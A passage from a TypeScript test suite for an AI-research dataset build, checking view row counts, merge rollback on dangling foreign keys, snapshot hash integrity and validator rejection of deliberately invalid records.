      expect(existsSync(join(tmpDist, 'views', 'v_comparative_labor_and_robot_density.json'))).toBe(true)
      const compLaborRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_comparative_labor_and_robot_density.json'), 'utf-8')
      ) as { country_iso2: string; period: string; prime_age_epop_25_54_pct: number | null }[]
      expect(compLaborRows.length).toBeGreaterThanOrEqual(60)
      expect(compLaborRows.filter((r) => r.country_iso2 === 'CN' && r.prime_age_epop_25_54_pct !== null).length).toBe(0)
      expect(existsSync(join(tmpDist, 'views', 'v_robotics_oem_scaling_audit.json'))).toBe(true)
      const oemAuditRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_robotics_oem_scaling_audit.json'), 'utf-8')
      ) as { id: string; claimed_to_verified_ratio: number | null }[]
      expect(oemAuditRows.length).toBe(15)
      expect(existsSync(join(tmpDist, 'views', 'v_robotics_deployments_panel.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_embodied_vla_landscape.json'))).toBe(true)
      const vlaRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_embodied_vla_landscape.json'), 'utf-8')) as {
        id: string
        sim_to_real_hours_ratio: number | null
        motor_to_semantic_freq_ratio: number | null
      }[]
      expect(vlaRows.length).toBeGreaterThanOrEqual(24)
      expect(existsSync(join(tmpDist, 'views', 'v_forecast_scorecard.json'))).toBe(true)
      const fcstRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_forecast_scorecard.json'), 'utf-8')) as {
        forecast_id: string
        probability_0_to_1: number
        outcome_resolved: 0 | 1 | null
        is_resolved: number
        brier_score: number | null
        computed_brier_score: number | null
        log_loss: number | null
        computed_log_loss: number | null
      }[]
      expect(fcstRows.length).toBeGreaterThanOrEqual(44)
      for (const fr of fcstRows) {
        if (fr.is_resolved === 1 && fr.outcome_resolved !== null) {
          expect(fr.brier_score).not.toBeNull()
          expect(fr.computed_brier_score).not.toBeNull()
          expect(Math.abs((fr.brier_score ?? 0) - (fr.computed_brier_score ?? 0))).toBeLessThanOrEqual(1e-4)
          expect(fr.log_loss).not.toBeNull()
          expect(fr.computed_log_loss).not.toBeNull()
          expect(Math.abs((fr.log_loss ?? 0) - (fr.computed_log_loss ?? 0))).toBeLessThanOrEqual(1e-3)
        }
      }
      expect(existsSync(join(tmpDist, 'views', 'v_security_threat_audits.json'))).toBe(true)
      const secRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_security_threat_audits.json'), 'utf-8')) as {
        audit_id: string
        security_domain: string
        empirical_metric_unit: string | null
        baseline_metric_unit: string | null
        computed_ratio_to_baseline: number | null
      }[]
      expect(secRows.length).toBeGreaterThanOrEqual(171)
      const secByDomain = new Map<string, number>()
      for (const r of secRows) {
        secByDomain.set(r.security_domain, (secByDomain.get(r.security_domain) ?? 0) + 1)
      }
      expect(secByDomain.size).toBe(8)
      expect(secByDomain.get('cyber_offense_defense')).toBe(26)
      expect(secByDomain.get('agentic_prompt_injection')).toBe(20)
      expect(secByDomain.get('data_poisoning_supply_chain')).toBe(13)
      expect(secByDomain.get('weight_security_proliferation')).toBe(28)
      expect(secByDomain.get('cbrn_dual_use_uplift')).toBe(28)
      expect(secByDomain.get('alignment_control_integrity')).toBe(30)
      expect(secByDomain.get('identity_fraud_cognitive_warfare') ?? 0).toBeGreaterThanOrEqual(14)
      expect(secByDomain.get('autonomous_military_escalation') ?? 0).toBeGreaterThanOrEqual(12)
      expect(
        secRows.every(
          (r) =>
            !(
              r.empirical_metric_unit !== null &&
              r.baseline_metric_unit !== null &&
              r.empirical_metric_unit !== r.baseline_metric_unit &&
              r.computed_ratio_to_baseline !== null
            )
        )
      ).toBe(true)
      expect(
        JSON.parse(readFileSync(join(tmpDist, 'views', 'v_copyright_litigation_timeline.json'), 'utf-8')).length
      ).toBe(46)
      expect(
        JSON.parse(readFileSync(join(tmpDist, 'views', 'v_geopolitical_export_controls.json'), 'utf-8')).length
      ).toBe(33)
      expect(JSON.parse(readFileSync(join(tmpDist, 'views', 'v_supply_chain_disasters.json'), 'utf-8')).length).toBe(21)
      expect(
        JSON.parse(readFileSync(join(tmpDist, 'views', 'v_antitrust_acquihire_rulings.json'), 'utf-8')).length
      ).toBe(10)
      expect(JSON.parse(readFileSync(join(tmpDist, 'views', 'v_grid_land_zoning_policy.json'), 'utf-8')).length).toBe(
        36
      )
      expect(existsSync(join(tmpDist, 'views', 'v_claim_audits.json'))).toBe(true)
      const claimRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_claim_audits.json'), 'utf-8')) as {
        claim_id: string
        issuer_org_id: string
        audit_dimension: string | null
        evidence_tier: string | null
        is_resolved: number
      }[]
      expect(claimRows.length).toBeGreaterThanOrEqual(36)
      for (const lab of ['openai', 'anthropic', 'google-deepmind', 'meta-ai', 'xai']) {
        expect(claimRows.filter((r) => r.issuer_org_id === lab).length).toBeGreaterThanOrEqual(6)
      }
      const teslaClaim = claimRows.find((r) => r.claim_id === 'claim-tesla-optimus-20k-week')
      expect(teslaClaim?.audit_dimension).toBe('timeline_forecast_accuracy')
      expect(teslaClaim?.evidence_tier).toBe('E2_DISCLOSED_QUALITATIVE')
      expect(existsSync(join(tmpDist, 'views', 'v_geopolitical_export_controls.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_supply_chain_disasters.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_spof_blast_radius.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_grid_interconnection_queues.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_electricity_prices_and_dc_load.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_grid_land_zoning_policy.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_macro_capex_and_labor_share.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_white_collar_and_apprenticeship_cliff.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_macro_debt_reconsolidation.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_historical_bubble_cliometrics.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_automation_demand_signals.json'))).toBe(true)
      expect(existsSync(join(tmpDist, 'views', 'v_ecological_ground_truth.json'))).toBe(true)

      const ecoRows = JSON.parse(readFileSync(join(tmpDist, 'views', 'v_ecological_ground_truth.json'), 'utf-8')) as {
        study_id: string
        domain_pillar: string | null
        control_baseline: string | null
        measured_effect_pct: number | null
        perception_reality_gap_pp: number | null
        novelty_tier: string | null
      }[]
      expect(ecoRows.length).toBeGreaterThanOrEqual(34)
      const ecoPillars = new Set(ecoRows.map((r) => r.domain_pillar))
      expect(ecoPillars.has('developer_software')).toBe(true)
      expect(ecoPillars.has('clinical_medicine')).toBe(true)
      expect(ecoPillars.has('legal_governance')).toBe(true)
      expect(ecoPillars.has('enterprise_knowledge_work')).toBe(true)
      expect(ecoPillars.has('scientific_discovery')).toBe(true)
      expect(
        ecoRows.every((r) => !(r.control_baseline === 'observational_no_control' && r.measured_effect_pct !== null))
      ).toBe(true)
      expect(ecoRows.filter((r) => r.novelty_tier === 'tier4_paradigm_new_theory').length).toBe(0)
      const metrEarly = ecoRows.find((r) => r.study_id === 'study-metr-early-2025-oss-dev-rct')
      expect(metrEarly?.domain_pillar).toBe('developer_software')
      expect(metrEarly?.perception_reality_gap_pp).toBe(38.8)

      const demandRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_automation_demand_signals.json'), 'utf-8')
      ) as {
        indicator_id: string
        panel_dimension: string
        baseline_period: string
        baseline_value: number | null
        latest_value: number | null
        delta_value: number | null
        source_id: string
      }[]
      expect(demandRows.length).toBe(16)
      expect(
        demandRows.every((r) => r.baseline_value !== null && r.latest_value !== null && r.delta_value !== null)
      ).toBe(true)
      expect(demandRows.every((r) => r.source_id.length > 0)).toBe(true)
      const panelCounts = demandRows.reduce<Record<string, number>>((acc, r) => {
        acc[r.panel_dimension] = (acc[r.panel_dimension] ?? 0) + 1
        return acc
      }, {})
      expect(panelCounts).toEqual({
        factor_share: 3,
        sector_output_employment: 6,
        wages_and_apprenticeship: 5,
        capex_demand_coupling: 2
      })
      expect(demandRows.find((r) => r.indicator_id === 'coe_share_of_gdp_sec')?.latest_value).toBe(49.754)
      expect(demandRows.find((r) => r.indicator_id === 'cps11b_age20_24_sw_dev_share_pct')?.baseline_period).toBe(
        '2020'
      )
      expect(demandRows.find((r) => r.indicator_id === 'hyperscaler_ttm_capex_pct_us_coe')?.latest_value).toBe(4.314)

      const bubbleRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_historical_bubble_cliometrics.json'), 'utf-8')
      ) as {
        id: string
        is_ongoing_cycle: number
        elapsed_or_completed_patience_quarters: number
        source_count: number
        asset_useful_life_years: number
      }[]
      expect(bubbleRows.length).toBe(8)
      const aiBubble = bubbleRows.find((r) => r.id === 'ai-cycle-2022-present')
      expect(aiBubble?.is_ongoing_cycle).toBe(1)
      expect(aiBubble?.elapsed_or_completed_patience_quarters).toBe(16)
      expect(aiBubble?.source_count).toBeGreaterThanOrEqual(1)
      expect(aiBubble?.asset_useful_life_years).toBe(4.5)

      const reconRows = JSON.parse(
        readFileSync(join(tmpDist, 'views', 'v_macro_debt_reconsolidation.json'), 'utf-8')
      ) as {
        org_id: string
        unconsolidated_vie_rvg_exposure_usd_b: number
        nvda_non_overlapping_backstops_usd_b: number
        undrawn_lab_equity_commitments_usd_b: number
      }[]
      expect(reconRows.length).toBe(8)
      const metaRecon = reconRows.find((r) => r.org_id === 'meta-ai')
      expect(metaRecon?.unconsolidated_vie_rvg_exposure_usd_b).toBe(45.196)
      expect(metaRecon?.nvda_non_overlapping_backstops_usd_b).toBe(0)
      const nvdaRecon = reconRows.find((r) => r.org_id === 'nvidia')
      expect(nvdaRecon?.nvda_non_overlapping_backstops_usd_b).toBe(178)
      const amznRecon = reconRows.find((r) => r.org_id === 'amazon')
      expect(amznRecon?.undrawn_lab_equity_commitments_usd_b).toBe(15)
      const msftRecon = reconRows.find((r) => r.org_id === 'microsoft')
      expect(msftRecon?.undrawn_lab_equity_commitments_usd_b).toBe(1)

      const db = new Database(dbResult.dbPath, { readonly: true })
      try {
        const skydiveHits = db
          .query(`SELECT entity_type, entity_id FROM search_index WHERE search_index MATCH 'Skydive'`)
          .all()
        expect(skydiveHits.length).toBeGreaterThanOrEqual(2)

        const spofHits = db
          .query(`SELECT entity_type, entity_id FROM search_index WHERE search_index MATCH 'Zeiss OR Ajinomoto'`)
          .all()
        expect(spofHits.length).toBeGreaterThanOrEqual(2)

        const topFields = db
          .query(`SELECT id, rlvr_verifiability_score_1_5 FROM v_field_capability_matrix LIMIT 5`)
          .all() as { id: string; rlvr_verifiability_score_1_5: number }[]
        expect(topFields.length).toBe(5)
        expect(topFields.some((f) => f.id === 'field/software-engineering')).toBe(true)

        const zoningRows = db
          .query(
            `SELECT event_id, linked_facility_count, linked_facility_planned_gw FROM v_grid_land_zoning_policy WHERE event_id = 'pse-us-ferc-er24-2172-talen-aws-2024'`
          )
          .all() as { event_id: string; linked_facility_count: number; linked_facility_planned_gw: number }[]
        expect(zoningRows.length).toBe(1)
        expect(zoningRows[0]?.linked_facility_count).toBe(1)
        expect(zoningRows[0]?.linked_facility_planned_gw).toBe(0.212)
      } finally {
        db.close()
      }

      // Verify Croissant JSON-LD structure
      const croissant = JSON.parse(readFileSync(dbResult.croissantPath, 'utf-8')) as {
        '@type': string
        distribution: unknown[]
      }
      expect(croissant['@type']).toBe('sc:Dataset')
      expect(croissant.distribution.length).toBeGreaterThanOrEqual(35)

      // Export Parquet and round-trip verify with hyparquet
      const pqResult = exportParquet(REPO_ROOT, join(tmpDist, 'parquet'))
      expect(pqResult.files.length).toBeGreaterThanOrEqual(15)

      for (const file of pqResult.files) {
        const rawBytes = readFileSync(file.path)
        const arrayBuffer = rawBytes.buffer.slice(rawBytes.byteOffset, rawBytes.byteOffset + rawBytes.byteLength)
        const readRows = await parquetReadObjects({ file: arrayBuffer })
        expect(readRows.length).toBe(file.rows)
      }
    } finally {
      rmSync(tmpDist, { recursive: true, force: true })
    }
  }, 30_000)

  test('mergeStagedRun passes 4-pass validateDataset on valid multi-table merge and atomically rolls back on dangling FK', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-merge-cli-'))
    try {
      copyRepoToTmp(tmp)
      const preReport = validateDataset(tmp)
      expect(preReport.ok).toBe(true)

      const prismaOk = new PrismaTracker({
        sweepId: 'sweep-cli-merge-ok',
        paperId: 'paper_1',
        databasesQueried: ['openrouter'],
        searchQueryExact: 'cli-merge-test',
        gitSha: '1234567'
      }).finalize().log

      // 1. Valid multi-table staged run (sources + models_tier2 + aliases + evals + prisma_logs)
      stageRun({
        rootDir: tmp,
        runId: 'run-cli-valid',
        adapterId: 'cli-test',
        providerId: 'openrouter',
        prismaLog: prismaOk,
        tables: {
          sources: [
            {
              source_id: 'src-cli-merge-ok',
              source_kind: 'dataset',
              title: 'CLI Merge Test Source',
              authors_or_org: 'Test Harness',
              published_at: '2026-12-24',
              captured_at: '2026-12-24T12:00:00Z',
              canonical_url: 'https://example.org/cli-merge',
              license_spdx: 'CC-BY-4.0',
              storage_mode: 'metadata_only'
            }
          ],
          models_tier2: [
            {
              id: 'openai/gpt-4o-mini-2024-07',
              family_id: 'gpt',
              org_id: 'openai',
              era_id: 'epoch-3-omni-open-convergence',
              tier: 2,
              name: 'GPT-4o mini',
              release_date: '2024-07-18',
              modality_class: 'omni_multimodal',
              input_modalities: ['text', 'image'],
              output_modalities: ['text'],
              openness_level: 'L0_closed_api',
              license_spdx: 'Proprietary'
            }
          ],
          aliases: [
            {
              canonical_id: 'openai/gpt-4o-mini-2024-07',
              entity_type: 'model',
              provider_id: 'openrouter',
              external_id: 'openai/gpt-4o-mini-test'
            }
          ],
          evals: [
            {
              obs_id: 'obs-cli-merge-1',
              model_id: 'openai/gpt-4o-mini-2024-07',
              benchmark_id: 'bench/glue',
              benchmark_version: '1.0',
              score: 86.4,
              harness_name: 'lm-eval',
              elicitation_mode: 'zero_shot',
              source_type: 'independent',
              observed_at: '2026-12-24',
              source_id: 'src-cli-merge-ok'
            }
          ]
        }
      })

      const okMerge = mergeStagedRun(tmp, 'run-cli-valid', {
        apply: true,
        validateAfter: (dir) => validateDataset(dir)
      })
      expect(okMerge.ok).toBe(true)
      expect(okMerge.applied).toBe(true)
      expect(okMerge.rolledBack).toBe(false)

      const postReport = validateDataset(tmp)
      expect(postReport.ok).toBe(true)
      expect(postReport.counts.models_tier2).toBe(preReport.counts.models_tier2 + 1)
      expect(postReport.counts.evals).toBe(preReport.counts.evals + 1)
      expect(postReport.counts.prisma_logs).toBe(preReport.counts.prisma_logs + 1)

      // 2. Dangling FK in staged run -> post-merge validator rejects & rolls back ALL modified files
      const sourcesBefore = readFileSync(join(tmp, 'data/observations/sources.jsonl'), 'utf-8')
      const evalsBefore = readFileSync(join(tmp, 'data/observations/evals.jsonl'), 'utf-8')
      const prismaBefore = readFileSync(join(tmp, 'data/audits/prisma-logs.jsonl'), 'utf-8')

      const prismaBad = new PrismaTracker({
        sweepId: 'sweep-cli-merge-bad-fk',
        paperId: 'paper_1',
        databasesQueried: ['openrouter'],
        searchQueryExact: 'bad-fk-test',
        gitSha: '1234567'
      }).finalize().log

      stageRun({
        rootDir: tmp,
        runId: 'run-cli-bad-fk',
        adapterId: 'cli-test',
        providerId: 'openrouter',
        prismaLog: prismaBad,
        tables: {
          sources: [
            {
              source_id: 'src-cli-should-rollback',
              source_kind: 'dataset',
              title: 'Should Roll Back',
              authors_or_org: 'Test Harness',
              published_at: '2026-12-24',
              captured_at: '2026-12-24T12:00:00Z',
              canonical_url: 'https://example.org/rollback',
              license_spdx: 'CC-BY-4.0',
              storage_mode: 'metadata_only'
            }
          ],
          evals: [
            {
              obs_id: 'obs-cli-dangling-bench',
              model_id: 'openai/o3',
              benchmark_id: 'bench/does-not-exist',
              benchmark_version: '1.0',
              score: 50.0,
              harness_name: 'lm-eval',
              elicitation_mode: 'zero_shot',
              source_type: 'independent',
              observed_at: '2026-12-24',
              source_id: 'src-cli-should-rollback'
            }
          ]
        }
      })

      const badMerge = mergeStagedRun(tmp, 'run-cli-bad-fk', {
        apply: true,
        validateAfter: (dir) => validateDataset(dir)
      })
      expect(badMerge.ok).toBe(false)
      expect(badMerge.applied).toBe(false)
      expect(badMerge.rolledBack).toBe(true)
      expect(badMerge.errors.some((e) => e.includes('bench/does-not-exist'))).toBe(true)

      // Byte-for-byte rollback verification
      expect(readFileSync(join(tmp, 'data/observations/sources.jsonl'), 'utf-8')).toBe(sourcesBefore)
      expect(readFileSync(join(tmp, 'data/observations/evals.jsonl'), 'utf-8')).toBe(evalsBefore)
      expect(readFileSync(join(tmp, 'data/audits/prisma-logs.jsonl'), 'utf-8')).toBe(prismaBefore)
      expect(validateDataset(tmp).ok).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4 validates full_markdown_snapshot disk existence and SHA-256 integrity', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-snap-'))
    try {
      copyRepoToTmp(tmp)
      const mdBody = '# Synthetic MIT Model Card\n\nAggregate documentation snapshot.\n'
      const sha = createHash('sha256').update(mdBody).digest('hex')
      const relPath = 'content/sources/open-cards/test-mit-card.md'
      const sourcesPath = join(tmp, 'data/observations/sources.jsonl')
      const origSources = readFileSync(sourcesPath, 'utf-8').trimEnd()
      const row = JSON.stringify({
        source_id: 'src-test-mit-snapshot',
        source_kind: 'model_card',
        title: 'Test MIT Model Card',
        authors_or_org: 'Test Org',
        published_at: '2026-12-24',
        captured_at: '2026-12-24T12:00:00Z',
        canonical_url: 'https://huggingface.co/test/mit-model',
        wayback_url: null,
        license_spdx: 'MIT',
        storage_mode: 'full_markdown_snapshot',
        content_sha256: sha,
        local_path: relPath,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeFileSync(sourcesPath, `${origSources}\n${row}\n`, 'utf-8')

      // 1. Missing file on disk fails Pass 4
      const missingReport = validateDataset(tmp)
      expect(missingReport.ok).toBe(false)
      expect(missingReport.errors.some((e) => e.pass === 'policy' && e.message.includes('not found on disk'))).toBe(
        true
      )

      // 2. Matching file passes Pass 4
      mkdirSync(join(tmp, 'content/sources/open-cards'), { recursive: true })
      writeFileSync(join(tmp, relPath), mdBody, 'utf-8')
      expect(validateDataset(tmp).ok).toBe(true)

      // 3. Tampered file fails Pass 4 SHA-256 check
      writeFileSync(join(tmp, relPath), `${mdBody}tampered\n`, 'utf-8')
      const tamperedReport = validateDataset(tmp)
      expect(tamperedReport.ok).toBe(false)
      expect(tamperedReport.errors.some((e) => e.pass === 'policy' && e.message.includes('SHA-256 mismatch'))).toBe(
        true
      )
      // 4. Pass 4a.2: structured_digest_only pointing into open-cards/ or missing digest file
      writeFileSync(
        sourcesPath,
        `${origSources}\n${JSON.stringify({
          source_id: 'src-test-digest-wrong-dir',
          source_kind: 'system_card',
          title: 'Wrong Dir Digest Test',
          authors_or_org: 'Test Org',
          published_at: '2026-01-01',
          captured_at: '2026-01-01T00:00:00Z',
          canonical_url: 'https://example.org/digest-wrong',
          license_spdx: 'Proprietary',
          storage_mode: 'structured_digest_only',
          content_sha256: sha,
          local_path: 'content/sources/open-cards/should-be-blocked.md'
        })}\n${JSON.stringify({
          source_id: 'src-test-digest-missing',
          source_kind: 'system_card',
          title: 'Missing Digest Test',
          authors_or_org: 'Test Org',
          published_at: '2026-01-01',
          captured_at: '2026-01-01T00:00:00Z',
          canonical_url: 'https://example.org/digest-missing',
          license_spdx: 'Proprietary',
          storage_mode: 'structured_digest_only',
          content_sha256: sha,
          local_path: 'content/sources/digests/nonexistent-digest.md'
        })}\n`,
        'utf-8'
      )
      const digestRep = validateDataset(tmp)
      expect(digestRep.ok).toBe(false)
      expect(digestRep.errors.some((e) => e.message.includes('must live under "content/sources/digests/"'))).toBe(true)
      expect(digestRep.errors.some((e) => e.message.includes('digest file not found on disk'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4 scientific-integrity guards hard-fail on bounds, CI, params, pricing math, PRISMA diff, and temporal violations', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4-guards-'))
    try {
      copyRepoToTmp(tmp)
      expect(validateDataset(tmp).ok).toBe(true)

      const evalsPath = join(tmp, 'data/observations/evals.jsonl')
      const origEvals = readFileSync(evalsPath, 'utf-8').trimEnd()
      const pricingPath = join(tmp, 'data/observations/pricing-perf.jsonl')
      const origPricing = readFileSync(pricingPath, 'utf-8').trimEnd()
      const tier2Path = join(tmp, 'data/registries/models-tier2.jsonl')
      const origTier2 = readFileSync(tier2Path, 'utf-8').trimEnd()
      const prismaPath = join(tmp, 'data/audits/prisma-logs.jsonl')
      const origPrisma = readFileSync(prismaPath, 'utf-8').trimEnd()

      // 1. Out-of-bounds score & inverted CI & >90d pre-release & >30d pre-benchmark-intro
      const badEvals = [
        JSON.stringify({
          obs_id: 'obs-p4-oob',
          model_id: 'openai/o3',
          benchmark_id: 'bench/gpqa-diamond',
          benchmark_version: 'diamond',
          score: 105.0,
          ci_low: null,
          ci_high: null,
          harness_name: 'test',
          harness_version: null,
          elicitation_mode: 'zero_shot',
          reasoning_effort: null,
          inference_cost_usd_per_task: null,
          inference_cost_usd_total: null,
          inference_tokens_per_task: null,
          source_type: 'independent',
          observed_at: '2025-05-01',
          source_id: 'src-epoch-benchmark-data-2026-12-24'
        }),
        JSON.stringify({
          obs_id: 'obs-p4-bad-ci',
          model_id: 'openai/o3',
          benchmark_id: 'bench/gpqa-diamond',
          benchmark_version: 'diamond',
          score: 80.0,
          ci_low: 85.0,
          ci_high: 90.0,
          harness_name: 'test',
          harness_version: null,
          elicitation_mode: 'zero_shot',
          reasoning_effort: null,
          inference_cost_usd_per_task: null,
          inference_cost_usd_total: null,
          inference_tokens_per_task: null,
          source_type: 'independent',
          observed_at: '2025-05-01',
          source_id: 'src-epoch-benchmark-data-2026-12-24'
        }),
        JSON.stringify({
          obs_id: 'obs-p4-pre-release',
          model_id: 'openai/o3',
          benchmark_id: 'bench/gpqa-diamond',
          benchmark_version: 'diamond',
          score: 80.0,
          ci_low: null,
          ci_high: null,
          harness_name: 'test',
          harness_version: null,
          elicitation_mode: 'zero_shot',
          reasoning_effort: null,
          inference_cost_usd_per_task: null,
          inference_cost_usd_total: null,
          inference_tokens_per_task: null,
          source_type: 'independent',
          observed_at: '2024-12-01',
          source_id: 'src-epoch-benchmark-data-2026-12-24'
        }),
        JSON.stringify({
          obs_id: 'obs-p4-pre-bench',
          model_id: 'openai/gpt-4-0314',
          benchmark_id: 'bench/gpqa-diamond',
          benchmark_version: 'diamond',
          score: 35.0,
          ci_low: null,
          ci_high: null,
          harness_name: 'test',
          harness_version: null,
          elicitation_mode: 'zero_shot',
          reasoning_effort: null,
          inference_cost_usd_per_task: null,
          inference_cost_usd_total: null,
          inference_tokens_per_task: null,
          source_type: 'independent',
          observed_at: '2023-04-01',
          source_id: 'src-epoch-benchmark-data-2026-12-24'
        })
      ]
      writeFileSync(evalsPath, `${origEvals}\n${badEvals.join('\n')}\n`, 'utf-8')

      // 2. Active > total params
      writeFileSync(
        tier2Path,
        `${origTier2}\n${JSON.stringify({
          id: 'openai/p4-bad-params',
          family_id: 'gpt',
          org_id: 'openai',
          era_id: 'epoch-4-rlvr-agents-computer-use',
          tier: 2,
          name: 'Bad Params',
          release_date: '2026-01-01',
          parent_model_id: null,
          modality_class: 'llm_text',
          input_modalities: ['text'],
          output_modalities: ['text'],
          openness_level: 'L0_closed_api',
          license_spdx: 'Proprietary',
          params_total_b: 10,
          params_active_b: 25,
          context_window_tokens: null,
          effective_context_95pct: null,
          post_training_tags: [],
          consumer_hw_runnable_date: null,
          primary_source_ids: [],
          summary: 'Invalid active > total params'
        })}\n`,
        'utf-8'
      )

      // 3. Pricing blended formula mismatch, cached > input, and >90d pre-release
      writeFileSync(
        pricingPath,
        `${origPricing}\n${JSON.stringify({
          point_id: 'price-p4-bad-math',
          model_id: 'openai/o3',
          provider_host: 'test',
          observed_at: '2024-10-01',
          price_input_per_m_usd: 2.0,
          price_output_per_m_usd: 8.0,
          price_cached_input_per_m_usd: 3.0,
          blended_3to1_usd: 9.99,
          throughput_tok_s: null,
          ttft_ms: null,
          is_dynamic_sentinel: false,
          source_id: 'src-openrouter-models-2026-12-24'
        })}\n`,
        'utf-8'
      )

      // 4. PRISMA accounting mismatch
      writeFileSync(
        prismaPath,
        `${origPrisma}\n${JSON.stringify({
          sweep_id: 'sweep-p4-bad-prisma',
          paper_id: 'paper_1',
          executed_at: '2026-12-25T00:00:00Z',
          databases_queried: ['test'],
          search_query_exact: 'test',
          n_identified: 100,
          n_deduplicated: 10,
          n_screened: 85,
          n_excluded_by_reason: { noise: 50 },
          n_included: 30,
          git_sha: '1234567'
        })}\n`,
        'utf-8'
      )

      // 5. Pass 4f: Composites inverted CI, out-of-bounds Elo, vote_count <= 0, and >90d pre-release temporal violation
      const compPath = join(tmp, 'data/observations/composites.jsonl')
      const origComp = readFileSync(compPath, 'utf-8').trimEnd()
      writeFileSync(
        compPath,
        `${origComp}\n${JSON.stringify({
          point_id: 'comp-p4-bad',
          model_id: 'openai/o3',
          index_id: 'lmarena_text',
          index_version: 'lmarena-2024-10-01',
          value: 3500,
          ci_low: 1500,
          ci_high: 1400,
          vote_count: 0,
          elicitation_mode: null,
          observed_at: '2024-10-01',
          source_id: 'src-lmarena-text-2026-12-23'
        })}\n`,
        'utf-8'
      )

      // 6. Compute inverted FLOP bounds (low > mid > high)
      const computePath = join(tmp, 'data/observations/compute.jsonl')
      const origCompute = readFileSync(computePath, 'utf-8').trimEnd()
      writeFileSync(
        computePath,
        `${origCompute}\n${JSON.stringify({
          record_id: 'cmp-p4-bad-flops',
          model_id: 'openai/o3',
          training_flops_low: 5e25,
          training_flops_mid: 2e25,
          training_flops_high: 1e25,
          training_tokens_trillions: null,
          hardware_type: null,
          chip_count_est: null,
          training_power_mw: null,
          training_cost_usd_est: null,
          algo_efficiency_tags: [],
          energy_joules_per_task_est: null,
          estimation_method: 'disclosed_exact',
          confidence: 'high',
          source_id: 'src-epoch-notable-ai-models-2026-12-24'
        })}\n`,
        'utf-8'
      )

      // 7. Pass 3e: Milestone dangling linked_entity_id + Pass 4b MoE active == total contradiction
      const t2Path = join(tmp, 'data/registries/models-tier2.jsonl')
      const origT2 = readFileSync(t2Path, 'utf-8').trimEnd()
      writeFileSync(
        t2Path,
        `${origT2}\n${JSON.stringify({
          id: 'openai/p4-moe-equal-active',
          family_id: null,
          org_id: 'openai',
          era_id: 'epoch-4-rlvr-agents-computer-use',
          tier: 2,
          name: 'P4 MoE Equal Active',
          release_date: '2026-01-01',
          parent_model_id: null,
          modality_class: 'llm_text',
          input_modalities: ['text'],
          output_modalities: ['text'],
          openness_level: 'L2_open_weights_permissive',
          license_spdx: 'Apache-2.0',
          architecture_type: 'moe',
          is_standalone_release: true,
          params_total_b: 20,
          params_active_b: 20,
          context_window_tokens: 8192,
          effective_context_95pct: null,
          post_training_tags: [],
          consumer_hw_runnable_date: null,
          primary_source_ids: ['src-epoch-notable-ai-models-2026-12-24'],
          summary: 'Synthetic MoE model with active == total to verify Pass 4b catches sparse-MoE contradiction.'
        })}\n${JSON.stringify({
          id: 'openai/p4-bad-license-openness',
          family_id: null,
          org_id: 'openai',
          era_id: 'epoch-4-rlvr-agents-computer-use',
          tier: 2,
          name: 'P4 Bad License Openness',
          release_date: '2026-01-01',
          parent_model_id: null,
          modality_class: 'llm_text',
          input_modalities: ['text'],
          output_modalities: ['text'],
          openness_level: 'L2_open_weights_permissive',
          license_spdx: 'Open-Weights',
          architecture_type: 'dense',
          is_standalone_release: true,
          params_total_b: 7,
          params_active_b: 7,
          context_window_tokens: 8192,
          effective_context_95pct: null,
          post_training_tags: [],
          consumer_hw_runnable_date: null,
          primary_source_ids: ['src-hf-card-alibaba-qwen-qwen-2-5-72b'],
          summary: 'Synthetic L2 model with unverified generic Open-Weights license and duplicate HF repo URL.'
        })}\n`,
        'utf-8'
      )

      const msPath = join(tmp, 'data/observations/milestones.jsonl')
      const origMs = readFileSync(msPath, 'utf-8').trimEnd()
      writeFileSync(
        msPath,
        `${origMs}\n${JSON.stringify({
          event_id: 'ms-p3e-dangling-entity',
          date: '2026-01-01',
          epoch_id: 'epoch-4-rlvr-agents-computer-use',
          category: 'model_launch',
          title: 'Dangling Entity Test',
          summary: 'Should fail Pass 3e linked_entity_ids FK check.',
          linked_entity_ids: ['nonexistent-org-id'],
          source_id: 'src-epoch-notable-ai-models-2026-12-24'
        })}\n`,
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('obs-p4-oob') && e.message.includes('outside benchmark'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) => e.location.includes('obs-p4-bad-ci') && e.message.includes('falls outside confidence'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('obs-p4-pre-release') && e.message.includes('>90d limit'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('obs-p4-pre-bench') && e.message.includes('>30d limit'))).toBe(
        true
      )
      expect(
        rep.errors.some(
          (e) => e.location.includes('openai/p4-bad-params') && e.message.includes('params_active_b (25) exceeds')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('price-p4-bad-math') && e.message.includes('blended_3to1_usd'))
      ).toBe(true)
      expect(
        rep.errors.some(
